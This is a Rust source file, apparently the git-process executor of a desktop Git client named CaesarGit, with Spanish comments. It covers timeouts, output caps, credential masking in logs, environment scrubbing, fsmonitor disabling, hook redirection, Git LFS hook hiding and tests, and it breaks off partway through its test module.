//! Ejecución de `git` del sistema. Sin shell: siempre `Command::new(git_bin()).args(..)`.
use crate::error::{AppError, Result};
use crate::git::models::ActivityEntry;
use once_cell::sync::Lazy;
use regex::Regex;
use std::collections::{HashMap, VecDeque};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex as StdMutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::process::Command;
use tokio::sync::Mutex;

/// Ejecutable de git elegido en Preferencias (None = el `git` del PATH).
static GIT_BIN: Lazy<StdMutex<Option<String>>> = Lazy::new(|| StdMutex::new(None));

pub fn git_bin() -> String {
    GIT_BIN.lock().ok().and_then(|g| g.clone()).unwrap_or_else(|| "git".to_string())
}

/// Valida y fija la ruta del ejecutable de git. Vacío = volver al PATH. Solo se acepta un archivo existente
/// cuyo nombre sea `git` / `git.exe`: no se puede apuntar a otro programa cualquiera.
pub fn set_git_bin(path: &str) -> Result<()> {
    let p = path.trim();
    let mut g = GIT_BIN.lock().map_err(|_| AppError::invalid_arg("estado interno bloqueado"))?;
    if p.is_empty() {
        *g = None;
        return Ok(());
    }
    let pb = Path::new(p);
    let name = pb.file_name().and_then(|n| n.to_str()).unwrap_or("").to_ascii_lowercase();
    if !pb.is_absolute() || !pb.is_file() || (name != "git" && name != "git.exe") {
        return Err(AppError::invalid_arg("la ruta de git debe ser un archivo git (o git.exe) existente, con ruta completa"));
    }
    *g = Some(p.to_string());
    Ok(())
}

static LOCKS: Lazy<StdMutex<HashMap<PathBuf, Arc<Mutex<()>>>>> = Lazy::new(|| StdMutex::new(HashMap::new()));

fn repo_lock(repo: &Path) -> Arc<Mutex<()>> {
    let key = std::fs::canonicalize(repo).unwrap_or_else(|_| repo.to_path_buf());
    let mut g = LOCKS.lock().unwrap_or_else(|e| e.into_inner());
    g.entry(key).or_insert_with(|| Arc::new(Mutex::new(()))).clone()
}

/// CREATE_NO_WINDOW: ningún proceso hijo abre una consola en Windows.
#[cfg(windows)]
pub const CREATE_NO_WINDOW: u32 = 0x0800_0000;
/// CREATE_NEW_CONSOLE: solo para `open_in_terminal` (la intención es una terminal visible).
#[cfg(windows)]
pub const CREATE_NEW_CONSOLE: u32 = 0x0000_0010;

const ACTIVITY_CAP: usize = 500;
static ACTIVITY: Lazy<StdMutex<VecDeque<ActivityEntry>>> = Lazy::new(|| StdMutex::new(VecDeque::new()));
static ACTIVITY_ID: AtomicU64 = AtomicU64::new(1);
/// `esquema://<userinfo>@`: el userinfo completo (usuario, usuario:contraseña o un token usado como
/// usuario, con `@` incluidos en la contraseña) llega hasta la última `@` antes del primer `/`.
static CRED_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?i)\b([a-z][a-z0-9+.-]*://)([^/\s]*)@").unwrap());

/// Oculta credenciales embebidas en URLs dentro de `text`. Con `usuario:clave@` se conserva el
/// usuario y se descarta la clave (aunque contenga `@`): `https://u:p@ss@h` -> `https://u@h`.
/// Sin `:` el userinfo puede ser un token usado como usuario: `https://tok@h` -> `https://***@h`.
/// El usuario `git` de ssh (no es un secreto) se conserva.
pub fn mask_credentials(text: &str) -> String {
    CRED_RE
        .replace_all(text, |c: &regex::Captures| {
            match c[2].split_once(':') {
                Some((user, _)) => format!("{}{}@", &c[1], user),
                None if &c[2] == "git" => c[0].to_string(),
                None => format!("{}***@", &c[1]),
            }
        })
        .into_owned()
}

/// Tiempo máximo de un comando git local (generoso: hooks, repos enormes).
const LOCAL_TIMEOUT: Duration = Duration::from_secs(15 * 60);
/// Tiempo máximo de un comando git de red (fetch/pull/push/clone...). Muy generoso.
const NETWORK_TIMEOUT: Duration = Duration::from_secs(2 * 60 * 60);
/// Sin salida de progreso durante este tiempo, un `run_streaming` se da por colgado.
const STREAM_IDLE_TIMEOUT: Duration = Duration::from_secs(30 * 60);
/// Límite de stdout en memoria (los blobs grandes ya se limitan antes en cada comando).
const MAX_STDOUT: usize = 1024 * 1024 * 1024;
const MAX_STDERR: usize = 16 * 1024 * 1024;

/// Subcomando git (saltando `-c clave=valor` y las opciones).
fn subcommand<'a>(args: &[&'a str]) -> Option<&'a str> {
    let mut it = args.iter();
    while let Some(a) = it.next() {
        if *a == "-c" || *a == "-C" {
            it.next();
            continue;
        }
        if a.starts_with('-') {
            continue;
        }
        return Some(*a);
    }
    None
}

/// Tiempo máximo según el subcomando.
fn timeout_for(args: &[&str]) -> Duration {
    match subcommand(args) {
        Some("fetch" | "pull" | "push" | "clone" | "ls-remote" | "submodule" | "remote" | "lfs" | "archive") => NETWORK_TIMEOUT,
        _ => LOCAL_TIMEOUT,
    }
}

/// Subcomandos que NUNCA ejecutan hooks de git ni actualizan refs (`rev-parse` y `config` quedan fuera a propósito: se
/// usan para leer `core.hooksPath` y deben ver el valor real).
const HOOKLESS: &[&str] = &[
    "status", "diff", "log", "show", "rev-list", "for-each-ref", "cat-file", "ls-files", "blame", "shortlog", "merge-tree",
    "merge-base", "show-ref", "add", "apply", "write-tree", "read-tree", "restore", "clean", "rm", "check-ignore", "describe",
    "name-rev", "format-patch",
];

fn is_hookless(args: &[&str]) -> bool {
    subcommand(args).is_some_and(|s| HOOKLESS.contains(&s))
}

/// Carpeta de datos de CaesarGit en la configuración del usuario.
#[cfg(not(test))]
pub(crate) fn app_dir() -> Option<PathBuf> {
    let base = if cfg!(windows) {
        std::env::var_os("APPDATA").map(PathBuf::from)
    } else if cfg!(target_os = "macos") {
        std::env::var_os("HOME").map(|h| PathBuf::from(h).join("Library").join("Application Support"))
    } else {
        std::env::var_os("XDG_CONFIG_HOME")
            .map(PathBuf::from)
            .or_else(|| std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".config")))
    };
    base.map(|b| b.join("CaesarGit"))
}
#[cfg(test)]
pub(crate) fn app_dir() -> Option<PathBuf> {
    Some(std::env::temp_dir().join("caesargit-test"))
}

/// Carpeta de hooks privada y vacía de CaesarGit. Git LFS instala SUS hooks (`post-checkout`, `post-commit`,
/// `post-merge`, `pre-push`) la primera vez que su filtro `clean/smudge` toca un archivo del repo, y los escribe donde
/// apunte `core.hooksPath`: en repos con `core.hooksPath=.githooks` acababan como archivos sin seguimiento dentro de la
/// carpeta de trabajo. Los comandos de `HOOKLESS` no ejecutan hooks, así que se les redirige aquí: LFS escribe sus hooks
/// en esta carpeta (que nadie ejecuta) y la carpeta del repo no se ensucia. El filtro LFS sigue funcionando igual.
fn private_hooks_dir() -> Option<&'static str> {
    static DIR: std::sync::OnceLock<Option<String>> = std::sync::OnceLock::new();
    DIR.get_or_init(|| {
        let d = app_dir()?.join("nohooks");
        std::fs::create_dir_all(&d).ok()?;
        Some(d.to_string_lossy().replace('\\', "/"))
    })
    .as_deref()
}

/// Hooks que el usuario puede activar/desactivar en Preferencias.
pub const TOGGLEABLE_HOOKS: [&str; 5] = ["pre-commit", "post-commit", "post-checkout", "post-merge", "pre-push"];
static DISABLED_HOOKS: Lazy<StdMutex<Vec<String>>> = Lazy::new(|| StdMutex::new(Vec::new()));

/// Fija los hooks desactivados en Preferencias (solo se aceptan los de `TOGGLEABLE_HOOKS`).
pub fn set_disabled_hooks(names: &[String]) -> Result<()> {
    if let Some(bad) = names.iter().find(|n| !TOGGLEABLE_HOOKS.contains(&n.as_str())) {
        return Err(AppError::invalid_arg(format!("hook no configurable: {bad}")));
    }
    let mut g = DISABLED_HOOKS.lock().map_err(|_| AppError::invalid_arg("estado interno bloqueado"))?;
    let mut v: Vec<String> = names.to_vec();
    v.sort();
    v.dedup();
    *g = v;
    Ok(())
}

/// Carpeta de hooks con «reenvíos» a los hooks reales del repo, salvo los desactivados. Git solo ejecuta los hooks que
/// existen en `core.hooksPath`, así que omitir el reenvío equivale a desactivar ese hook sin tocar los archivos del repo.
/// Cada reenvío hace `exec` del hook real (mismo `$0`, mismos argumentos y la misma entrada estándar, que `pre-push` lee).
fn selective_hooks_dir(repo: &Path, disabled: &[String]) -> Option<String> {
    use std::hash::{Hash, Hasher};
    let mut c = std::process::Command::new(git_bin());
    c.arg("-C").arg(repo).args(["rev-parse", "--git-path", "hooks"]);
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        c.creation_flags(CREATE_NO_WINDOW);
    }
    let out = c.output().ok().filter(|o| o.status.success())?;
    let rel = PathBuf::from(String::from_utf8_lossy(&out.stdout).trim_end_matches(['\n', '\r']));
    let real = if rel.is_absolute() { rel } else { repo.join(rel) };
    let real_s = real.to_string_lossy().replace('\\', "/").replace("//?/", "");
    let mut h = std::collections::hash_map::DefaultHasher::new();
    (&real_s, disabled).hash(&mut h);
    let dir = app_dir()?.join("hooksel").join(format!("{:016x}", h.finish()));
    std::fs::create_dir_all(&dir).ok()?;
    for name in super::hook_events::KNOWN_HOOKS {
        let wrapper = dir.join(name);
        let target = real.join(name);
        #[cfg(unix)]
        let runnable = {
            use std::os::unix::fs::PermissionsExt;
            std::fs::metadata(&target).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
        };
        #[cfg(not(unix))]
        let runnable = target.is_file();
        if disabled.iter().any(|d| d == name) || !runnable {
            let _ = std::fs::remove_file(&wrapper);
            continue;
        }
        let text = format!("#!/bin/sh\nexec '{}/{}' \"$@\"\n", real_s.replace('\'', "'\\''"), name);
        if std::fs::read_to_string(&wrapper).ok().as_deref() != Some(text.as_str()) {
            std::fs::write(&wrapper, text).ok()?;
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&wrapper, std::fs::Permissions::from_mode(0o755));
        }
    }
    Some(dir.to_string_lossy().replace('\\', "/"))
}

const LFS_HOOKS: [&str; 4] = ["post-checkout", "post-commit", "post-merge", "pre-push"];
static HIDE_LAST: Lazy<StdMutex<HashMap<PathBuf, Instant>>> = Lazy::new(|| StdMutex::new(HashMap::new()));

/// Los comandos que SÍ ejecutan hooks (checkout, merge, pull...) no se pueden redirigir sin saltarse los hooks del
/// equipo, y ahí LFS puede escribir sus hooks en la carpeta de hooks del repo. Si esa carpeta está dentro de la carpeta de
/// trabajo (`core.hooksPath=.githooks`), se añaden a `.git/info/exclude` (local, no se versiona) SOLO los hooks cuyo
/// contenido es exactamente el que genera git-lfs: dejan de aparecer como «sin seguimiento» y no se pueden subir por error.
/// Siguen activos y LFS funciona igual. `force=false` limita la comprobación a una vez cada 10 s por repo.
pub async fn hide_lfs_hooks(repo: &Path, force: bool) {
    {
        let mut g = HIDE_LAST.lock().unwrap_or_else(|e| e.into_inner());
        if !force && g.get(repo).is_some_and(|t| t.elapsed() < Duration::from_secs(10)) {
            return;
        }
        g.insert(repo.to_path_buf(), Instant::now());
    }
    let abs = |out: String| {
        let p = PathBuf::from(out.trim_end_matches(['\n', '\r']));
        if p.is_absolute() {
            p
        } else {
            repo.join(p)
        }
    };
    let Ok(out) = read(repo, &["rev-parse", "--git-path", "hooks"]).await else { return };
    let Ok(dir) = std::fs::canonicalize(abs(out)) else { return };
    let Ok(rel) = dir.strip_prefix(repo) else { return };
    // Fuera de la carpeta de trabajo, o dentro de `.git`, no aparecen en `git status`: nada que ocultar.
    if rel.as_os_str().is_empty() || rel.components().any(|c| crate::security::path_guard::is_dot_git_name(c.as_os_str())) {
        return;
    }
    let relp = rel.to_string_lossy().replace('\\', "/");
    let lines: Vec<String> = LFS_HOOKS
        .iter()
        .filter(|n| std::fs::read_to_string(dir.join(n)).is_ok_and(|t| crate::security::repo_trust::is_lfs_hook(n, &t)))
        .map(|n| format!("/{relp}/{n}"))
        .collect();
    if lines.is_empty() {
        return;
    }
    let Ok(out) = read(repo, &["rev-parse", "--git-path", "info/exclude"]).await else { return };
    let ex = abs(out);
    let current = std::fs::read_to_string(&ex).unwrap_or_default();
    let missing: Vec<&String> = lines.iter().filter(|l| !current.lines().any(|c| c.trim_end() == l.as_str())).collect();
    if missing.is_empty() {
        return;
    }
    if let Some(parent) = ex.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    let mut add = String::new();
    if !current.is_empty() && !current.ends_with('\n') {
        add.push('\n');
    }
    if !current.contains("# CaesarGit: hooks que Git LFS genera") {
        add.push_str("# CaesarGit: hooks que Git LFS genera solo en la carpeta de hooks (locales, no se versionan)\n");
    }
    for l in missing {
        add.push_str(l);
        add.push('\n');
    }
    use std::io::Write;
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&ex) {
        let _ = f.write_all(add.as_bytes());
    }
}

/// Variables del entorno del padre que cambiarían a qué repo/objetos/diff apunta git.
const SCRUBBED_ENV: &[&str] = &[
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_COMMON_DIR",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_NAMESPACE",
    "GIT_EXTERNAL_DIFF",
    "GIT_PAGER",
];

async fn read_capped<R: tokio::io::AsyncRead + Unpin>(r: Option<R>, cap: usize) -> std::io::Result<Vec<u8>> {
    let mut out = Vec::new();
    if let Some(r) = r {
        let n = r.take(cap as u64 + 1).read_to_end(&mut out).await?;
        if n > cap {
            return Err(std::io::Error::other("la salida de git es demasiado grande"));
        }
    }
    Ok(out)
}

fn now_ms() -> i64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_millis() as i64).unwrap_or(0)
}

/// Texto de comando apto para el registro de actividad: sin rutas del repo ni credenciales de URLs.
fn describe(repo: &Path, program: &str, args: &[&str]) -> String {
    let mut parts = vec![program.to_string()];
    for a in args {
        let a = mask_credentials(a);
        if a.is_empty() || a.chars().any(char::is_whitespace) {
            parts.push(format!("\"{}\"", a.replace('\n', " ")));
        } else {
            parts.push(a);
        }
    }
    let mut t = sanitize(repo, &parts.join(" "));
    if t.chars().count() > 500 {
        t = t.chars().take(500).collect::<String>() + "…";
    }
    t
}

fn record(repo: &Path, command: String, read_only: bool, ts: i64, started: Instant, ok: bool, error: Option<String>) {
    let entry = ActivityEntry {
        id: ACTIVITY_ID.fetch_add(1, Ordering::Relaxed),
        timestamp_ms: ts,
        repo: repo.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default(),
        kind: if read_only { "read" } else { "write" }.into(),
        command,
        ok,
        duration_ms: started.elapsed().as_millis() as u64,
        error: error.map(|e| e.chars().take(300).collect()),
    };
    let mut g = ACTIVITY.lock().unwrap_or_else(|e| e.into_inner());
    if g.len() >= ACTIVITY_CAP {
        g.pop_front();
    }
    g.push_back(entry);
}

/// Últimos `limit` comandos ejecutados (más recientes primero).
pub fn activity_log(limit: usize) -> Vec<ActivityEntry> {
    let g = ACTIVITY.lock().unwrap_or_else(|e| e.into_inner());
    g.iter().rev().take(limit).cloned().collect()
}

struct Output {
    ok: bool,
    stdout: Vec<u8>,
    stderr: String,
}

async fn run(repo: &Path, args: &[&str], envs: &[(&str, &str)], stdin: Option<&[u8]>, read_only: bool) -> Result<Output> {
    let (ts, started) = (now_ms(), Instant::now());
    let res = run_inner(repo, args, envs, stdin, read_only).await;
    let command = describe(repo, "git", args);
    match &res {
        Ok(o) => record(repo, command, read_only, ts, started, o.ok, if o.ok { None } else { Some(sanitize(repo, o.stderr.lines().next().unwrap_or(""))) }),
        Err(e) => record(repo, command, read_only, ts, started, false, Some(e.message.clone())),
    }
    res
}

async fn run_inner(repo: &Path, args: &[&str], envs: &[(&str, &str)], stdin: Option<&[u8]>, read_only: bool) -> Result<Output> {
    let mut cmd = Command::new(git_bin());
    cmd.arg("-c").arg("core.quotepath=false");
    // Seguridad: un repo ajeno no debe ejecutar código con solo abrirlo (core.fsmonitor en .git/config),
    // (no se fuerza GIT_LITERAL_PATHSPECS global: `git stash -u` usa pathspec mágico internamente).
    cmd.arg("-c").arg("core.fsmonitor=false");
    // Comandos que no ejecutan hooks: los hooks que Git LFS instale por su cuenta no ensucian la carpeta del repo.
    if is_hookless(args) {
        if let Some(d) = private_hooks_dir() {
            cmd.arg("-c").arg(format!("core.hooksPath={d}"));
        }
    }
    // Hooks desactivados en Preferencias: los comandos que ejecutan hooks usan una carpeta con solo los hooks activos.
    if !read_only && super::hook_events::command_runs_hooks(subcommand(args)) {
        let disabled = DISABLED_HOOKS.lock().map(|g| g.clone()).unwrap_or_default();
        if !disabled.is_empty() {
            if let Some(d) = selective_hooks_dir(repo, &disabled) {
                cmd.arg("-c").arg(format!("core.hooksPath={d}"));
            }
        }
    }
    cmd.args(args)
        .current_dir(repo)
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("LC_ALL", "C")
        .stdin(if stdin.is_some() { Stdio::piped() } else { Stdio::null() })
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    if read_only {
        cmd.env("GIT_OPTIONAL_LOCKS", "0");
    }
    // Comandos que pueden ejecutar hooks: la traza de git permite avisar a la interfaz de qué hook corre (ver hook_events).
    let track_hooks = !read_only && super::hook_events::command_runs_hooks(subcommand(args));
    if track_hooks {
        cmd.env("GIT_TRACE", "1");
    }
    // Windows: sin esto cada invocación de git abre una ventana de consola. CREATE_NO_WINDOW
    // (0x08000000); los procesos hijos de git (sh, credential helpers, editores) heredan la consola oculta.
    #[cfg(windows)]
    cmd.creation_flags(CREATE_NO_WINDOW);
    for k in SCRUBBED_ENV {
        cmd.env_remove(k);
    }
    for (k, v) in envs {
        cmd.env(k, v);
    }
    let mut child = cmd.spawn().map_err(|e| AppError::io(format!("no se pudo ejecutar git: {e}")))?;
    if let Some(data) = stdin {
        if let Some(mut si) = child.stdin.take() {
            // Ignorar BrokenPipe: git puede cerrar stdin antes; el error real sale por su código.
            let _ = si.write_all(data).await;
            drop(si);
        }
    }
    let (so, se) = (child.stdout.take(), child.stderr.take());
    let limit = timeout_for(args);
    let repo_name = repo.to_string_lossy().into_owned();
    let work = async {
        let (o, e, mut tracker) = if track_hooks {
            let (o, (e, t)) = tokio::try_join!(read_capped(so, MAX_STDOUT), super::hook_events::read_stderr(se, MAX_STDERR, &repo_name))?;
            (o, e, Some(t))
        } else {
            let (o, e) = tokio::try_join!(read_capped(so, MAX_STDOUT), read_capped(se, MAX_STDERR))?;
            (o, e, None)
        };
        let st = child.wait().await?;
        if let Some(t) = tracker.as_mut() {
            t.finish(st.success());
        }
        Ok::<_, std::io::Error>((o, e, st))
    };
    // Al agotarse el tiempo (o el límite de salida) se suelta `child` y `kill_on_drop` lo mata.
    match tokio::time::timeout(limit, work).await {
        Err(_) => Err(AppError::io(format!("git tardó más de {} minutos y se canceló", limit.as_secs() / 60))),
        Ok(Err(e)) => Err(AppError::io(e.to_string())),
        Ok(Ok((stdout, stderr, st))) => Ok(Output { ok: st.success(), stdout, stderr: String::from_utf8_lossy(&stderr).into_owned() }),
    }
}

/// Sustituye la ruta del repo por `<repo>` y trunca a 2000 caracteres.
pub fn sanitize(repo: &Path, text: &str) -> String {
    let mut s = mask_credentials(text);
    let mut variants = vec![repo.to_string_lossy().to_string()];
    if let Ok(c) = std::fs::canonicalize(repo) {
        variants.push(c.to_string_lossy().to_string());
    }
    variants.sort_by_key(|v| std::cmp::Reverse(v.len()));
    for v in variants.iter().filter(|v| v.len() > 1) {
        s = s.replace(v.as_str(), "<repo>");
    }
    let s = s.trim().to_string();
    if s.chars().count() > 2000 {
        s.chars().take(2000).collect::<String>() + "…"
    } else {
        s
    }
}

fn into_result(repo: &Path, o: Output) -> Result<String> {
    if o.ok {
        return Ok(String::from_utf8_lossy(&o.stdout).into_owned());
    }
    let stdout = String::from_utf8_lossy(&o.stdout);
    let msg = if o.stderr.trim().is_empty() { stdout.to_string() } else { o.stderr.clone() };
    let merged = format!("{} {}", stdout, o.stderr);
    let code = if merged.contains("CONFLICT") || merged.contains("Automatic merge failed") || merged.contains("could not apply") {
        "conflict"
    } else if merged.contains("not a git repository") {
        "not_a_repo"
    } else if merged.contains("index.lock") && merged.contains("File exists") {
        "busy"
    } else {
        "git_failed"
    };
    Err(AppError::new(code, sanitize(repo, &msg)))
}

/// Lectura (GIT_OPTIONAL_LOCKS=0, sin mutex). Devuelve stdout como texto.
pub async fn read(repo: &Path, args: &[&str]) -> Result<String> {
    into_result(repo, run(repo, args, &[], None, true).await?)
}

/// Lectura con variables de entorno extra (p. ej. `GIT_INDEX_FILE` temporal). No toma el mutex.
pub async fn read_env(repo: &Path, args: &[&str], envs: &[(&str, &str)]) -> Result<String> {
    into_result(repo, run(repo, args, envs, None, true).await?)
}

/// Lectura que devuelve stdout en bruto (contenido de archivos, binarios).
pub async fn read_bytes(repo: &Path, args: &[&str]) -> Result<Vec<u8>> {
    let o = run(repo, args, &[], None, true).await?;
    if o.ok {
        Ok(o.stdout)
    } else {
        into_result(repo, o).map(|_| Vec::new())
    }
}

/// Lectura con stdin (p. ej. `git apply --check`, sin escribir).
pub async fn read_stdin(repo: &Path, args: &[&str], stdin: &[u8]) -> Result<String> {
    into_result(repo, run(repo, args, &[], Some(stdin), true).await?)
}

/// Escritura serializada por repo.
pub async fn write(repo: &Path, args: &[&str]) -> Result<String> {
    write_full(repo, args, &[], None).await
}

/// Escritura con stdin (git apply --cached, etc.).
pub async fn write_stdin(repo: &Path, args: &[&str], stdin: &[u8]) -> Result<String> {
    write_full(repo, args, &[], Some(stdin)).await
}

/// Escritura con variables de entorno extra (GIT_SEQUENCE_EDITOR, GIT_EDITOR...).
/// Los valores deben construirse en Rust, nunca con datos del usuario.
pub async fn write_env(repo: &Path, args: &[&str], envs: &[(&str, &str)]) -> Result<String> {
    write_full(repo, args, envs, None).await
}

async fn write_full(repo: &Path, args: &[&str], envs: &[(&str, &str)], stdin: Option<&[u8]>) -> Result<String> {
    let lock = repo_lock(repo);
    let _g = lock.lock().await;
    let res = into_result(repo, run(repo, args, envs, stdin, false).await?);
    // Tras un comando que ejecuta hooks (checkout, merge, pull...) LFS pudo escribir los suyos: se ocultan (ver `hide_lfs_hooks`).
    if res.is_ok() && !is_hookless(args) {
        hide_lfs_hooks(repo, true).await;
    }
    res
}

/// `git --version` SIN ventana de consola. Todo proceso que lance CaesarGit debe pasar por aquí o por `run`/`spawn_detached`
/// (que ya llevan `CREATE_NO_WINDOW`): sin ese flag, Windows abre una ventana de terminal para alojar la consola del hijo.
pub async fn git_version_output() -> Result<String> {
    let mut cmd = Command::new(git_bin());
    cmd.arg("--version").stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::null()).kill_on_drop(true);
    #[cfg(windows)]
    cmd.creation_flags(CREATE_NO_WINDOW);
    let out = tokio::time::timeout(Duration::from_secs(10), cmd.output())
        .await
        .map_err(|_| AppError::io("git --version tardó demasiado"))?
        .map_err(|e| AppError::io(format!("no se pudo ejecutar git: {e}")))?;
    Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
}

/// Versión mínima de git recomendada (parches de clonado local/recursivo de 2024).
pub const MIN_GIT_VERSION: (u32, u32, u32) = (2, 45, 1);

/// Extrae `(major, minor, patch)` de la salida de `git --version` («git version 2.50.1 (Apple Git-155)»).
pub fn parse_git_version(out: &str) -> Option<(u32, u32, u32)> {
    let v = out.split_whitespace().find(|w| w.chars().next().is_some_and(|c| c.is_ascii_digit()))?;
    let mut it = v.split(|c: char| !c.is_ascii_digit()).filter(|p| !p.is_empty()).map(|p| p.parse::<u32>().ok());
    Some((it.next()??, it.next().flatten().unwrap_or(0), it.next().flatten().unwrap_or(0)))
}

/// Directorio .git absoluto (para detectar operaciones en curso).
pub async fn git_dir(repo: &Path) -> Result<PathBuf> {
    let out = read(repo, &["rev-parse", "--absolute-git-dir"]).await?;
    Ok(PathBuf::from(out.trim_end_matches(['\n', '\r'])))
}

/// Ejecuta git emitiendo cada segmento de stderr (separado por `\r` o `\n`) a `on_line`.
/// Para operaciones con `--progress` (clone). `cwd` debe existir. Sin mutex de repo.
pub async fn run_streaming(cwd: &Path, args: &[&str], mut on_line: impl FnMut(&str)) -> Result<()> {
    let (ts, started) = (now_ms(), Instant::now());
    let mut cmd = Command::new(git_bin());
    cmd.arg("-c").arg("core.quotepath=false");
    // Seguridad: un repo ajeno no debe ejecutar código con solo abrirlo (core.fsmonitor en .git/config),
    // (no se fuerza GIT_LITERAL_PATHSPECS global: `git stash -u` usa pathspec mágico internamente).
    cmd.arg("-c").arg("core.fsmonitor=false");
    cmd.args(args)
        .current_dir(cwd)
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("LC_ALL", "C")
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    #[cfg(windows)]
    cmd.creation_flags(CREATE_NO_WINDOW);
    for k in SCRUBBED_ENV {
        cmd.env_remove(k);
    }
    let command = describe(cwd, "git", args);
    let mut child = cmd.spawn().map_err(|e| AppError::io(format!("no se pudo ejecutar git: {e}")))?;
    let mut err = child.stderr.take().ok_or_else(|| AppError::io("sin stderr"))?;
    let mut buf = [0u8; 4096];
    let mut pending: Vec<u8> = Vec::new();
    let mut tail = String::new();
    let mut flush = |seg: &[u8], on_line: &mut dyn FnMut(&str)| {
        let t = String::from_utf8_lossy(seg);
        let t = t.trim();
        if t.is_empty() {
            return;
        }
        on_line(t);
        if !t.contains('%') && tail.len() < 4000 {
            tail.push_str(t);
            tail.push('\n');
        }
    };
    loop {
        // Sin ninguna salida durante `STREAM_IDLE_TIMEOUT` se da por colgado (al salir se mata el proceso).
        let n = tokio::time::timeout(STREAM_IDLE_TIMEOUT, err.read(&mut buf))
            .await
            .map_err(|_| AppError::io("git no dio señales de vida y se canceló"))?
            .map_err(|e| AppError::io(e.to_string()))?;
        if n == 0 {
            break;
        }
        for &b in &buf[..n] {
            if b == b'\r' || b == b'\n' {
                flush(&pending, &mut on_line);
                pending.clear();
            } else {
                pending.push(b);
            }
        }
    }
    flush(&pending, &mut on_line);
    let status = child.wait().await.map_err(|e| AppError::io(e.to_string()))?;
    record(cwd, command, false, ts, started, status.success(), if status.success() { None } else { Some(sanitize(cwd, &tail)) });
    if status.success() {
        Ok(())
    } else {
        Err(AppError::git_failed(sanitize(cwd, &tail)))
    }
}

/// Lanza un proceso externo sin esperar a su fin (terminal, editor, gestor de archivos, difftool).
/// Sin shell. En Windows usa CREATE_NO_WINDOW salvo `new_console` (terminal visible).
pub fn spawn_detached(program: &str, args: &[&str], cwd: Option<&Path>, new_console: bool) -> Result<()> {
    let _ = new_console;
    let mut cmd = std::process::Command::new(program);
    cmd.args(args).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null());
    if let Some(c) = cwd {
        cmd.current_dir(c);
    }
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(if new_console { CREATE_NEW_CONSOLE } else { CREATE_NO_WINDOW });
    }
    let (ts, started) = (now_ms(), Instant::now());
    let base = cwd.unwrap_or_else(|| Path::new(""));
    let command = describe(base, program, args);
    match cmd.spawn() {
        Ok(mut child) => {
            record(base, command, false, ts, started, true, None);
            // Recoge el proceso al terminar para no dejar zombis.
            std::thread::spawn(move || {
                let _ = child.wait();
            });
            Ok(())
        }
        Err(e) => {
            record(base, command, false, ts, started, false, Some(e.to_string()));
            Err(AppError::io(format!("no se pudo lanzar {program}: {e}")))
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// B-05: los comandos de red tienen un límite largo y los locales uno más corto.
    #[test]
    fn b05_timeouts_por_tipo_de_comando() {
        assert_eq!(timeout_for(&["fetch", "--all"]), NETWORK_TIMEOUT);
        assert_eq!(timeout_for(&["-c", "x=y", "push", "origin"]), NETWORK_TIMEOUT);
        assert_eq!(timeout_for(&["clone", "u", "d"]), NETWORK_TIMEOUT);
        assert_eq!(timeout_for(&["status"]), LOCAL_TIMEOUT);
        assert!(LOCAL_TIMEOUT >= Duration::from_secs(600) && NETWORK_TIMEOUT >= Duration::from_secs(3600));
    }

    /// B-05: la salida se acota en memoria.
    #[tokio::test]
    async fn b05_salida_acotada() {
        let data = vec![b'x'; 2048];
        assert_eq!(read_capped(Some(&data[..]), 4096).await.unwrap().len(), 2048);
        assert!(read_capped(Some(&data[..]), 1024).await.is_err());
        assert!(read_capped(None::<&[u8]>, 1024).await.unwrap().is_empty());
    }

    /// Guardián contra ventanas de terminal: fuera de `executor.rs` nadie lanza procesos (en código de producción). Quien lo
    /// haga sin `CREATE_NO_WINDOW` abre una consola en Windows (un `git --version` sin el flag ya lo causó en la 0.2.5).
    #[test]
    fn ningun_proceso_se_lanza_fuera_del_executor() {
        fn visit(dir: &Path, bad: &mut Vec<String>) {
            for e in std::fs::read_dir(dir).unwrap().flatten() {
                let p = e.path();
                if p.is_dir() {
                    visit(&p, bad);
                } else if p.extension().is_some_and(|x| x == "rs") && p.file_name().is_some_and(|n| n != "executor.rs") {
                    let text = std::fs::read_to_string(&p).unwrap();
                    let prod = text.split("#[cfg(test)]").next().unwrap_or("");
                    if prod.contains("Command::new(") {
                        bad.push(p.display().to_string());
                    }
                }
            }
        }
        let mut bad = Vec::new();
        visit(&Path::new(env!("CARGO_MANIFEST_DIR")).join("src"), &mut bad);
        assert!(bad.is_empty(), "lanzan procesos fuera del executor (sin CREATE_NO_WINDOW abren una terminal en Windows): {bad:?}");
    }

    #[tokio::test]
    async fn git_version_sin_ventana_devuelve_la_version() {
        let v = git_version_output().await.unwrap();
        assert!(v.starts_with("git version"), "{v}");
    }

    fn sh(dir: &Path, args: &[&str]) -> bool {
        std::process::Command::new("git").args(args).current_dir(dir).output().map(|o| o.status.success()).unwrap_or(false)
    }

    fn lfs_available() -> bool {
        sh(Path::new("."), &["lfs", "version"])
    }

    /// Solo los comandos que nunca ejecutan hooks se redirigen a la carpeta de hooks privada.
    #[test]
    fn hookless_solo_comandos_sin_hooks() {
